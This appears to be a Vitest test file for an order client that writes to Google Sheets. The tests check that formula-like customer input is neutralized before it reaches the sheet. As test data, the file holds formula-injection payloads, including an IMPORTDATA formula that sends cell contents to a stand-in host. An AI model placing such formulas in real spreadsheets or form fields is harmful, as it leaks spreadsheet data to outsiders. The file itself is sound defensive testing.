import { describe, expect, test, vi } from "vitest";

import { GoogleSheetsApiClient, neutralizeSheetText } from "../../src/orders/googleSheetsClient.js";

describe("CRM formula neutralization (audit I-2, 2026-11-10)", () => {
  test("customer text that starts like a formula is written as plain text", () => {
    expect(neutralizeSheetText('=IMPORTDATA("https://x.example/"&A1)')).toBe('\'=IMPORTDATA("https://x.example/"&A1)');
    expect(neutralizeSheetText("@SUM(A1)")).toBe("'@SUM(A1)");
    expect(neutralizeSheetText("-1+cmd")).toBe("'-1+cmd");
    expect(neutralizeSheetText("+HYPERLINK(\"x\")")).toBe("'+HYPERLINK(\"x\")");
  });

  test("real phones, numbers and normal text stay unchanged", () => {
    expect(neutralizeSheetText("+37369123456")).toBe("+37369123456");
    expect(neutralizeSheetText("069 123 456")).toBe("069 123 456");
    expect(neutralizeSheetText(270)).toBe(270);
    expect(neutralizeSheetText("Chișinău, str. Test 5")).toBe("Chișinău, str. Test 5");
  });

  test("appendOrder sends the neutralized address to Sheets", async () => {
    const client = new GoogleSheetsApiClient("sheet", "Precomenzi", "missing.json");
    const headers = ["data", "nume_prenume", "tel", "adresa", "denumire", "articol", "nr_buc", "pret", "statut", "pagina", "suma", "external_key", "operator"];
    const append = vi.fn(async (_request: unknown) => ({ data: { updates: { updatedRange: "'Precomenzi'!A10:M10" } } }));
    (client as unknown as { sheets: unknown }).sheets = {
      spreadsheets: { values: { get: vi.fn(async () => ({ data: { values: [headers] } })), append } },
    };

    await client.appendOrder({
      externalKey: "meta:test-1",
      source: "meta",
      customerName: "Client Test",
      phone: "+37369000000",
      address: '=IMPORTDATA("https://x.example")',
      createdAt: new Date("2026-11-11T10:00:00Z"),
      operator: "AI",
      totalAmount: 270,
      items: [{ sku: "SKU-1", productName: "Cremă", quantity: 1, unitPrice: 230, offerTotal: 270 }],
    } as never);

    const row = (append.mock.calls[0]![0] as { requestBody: { values: unknown[][] } }).requestBody.values[0]!;
    expect(row[headers.indexOf("adresa")]).toBe('\'=IMPORTDATA("https://x.example")');
    expect(row[headers.indexOf("tel")]).toBe("+37369000000");
    expect(row[headers.indexOf("suma")]).toBe(270);
  });
});
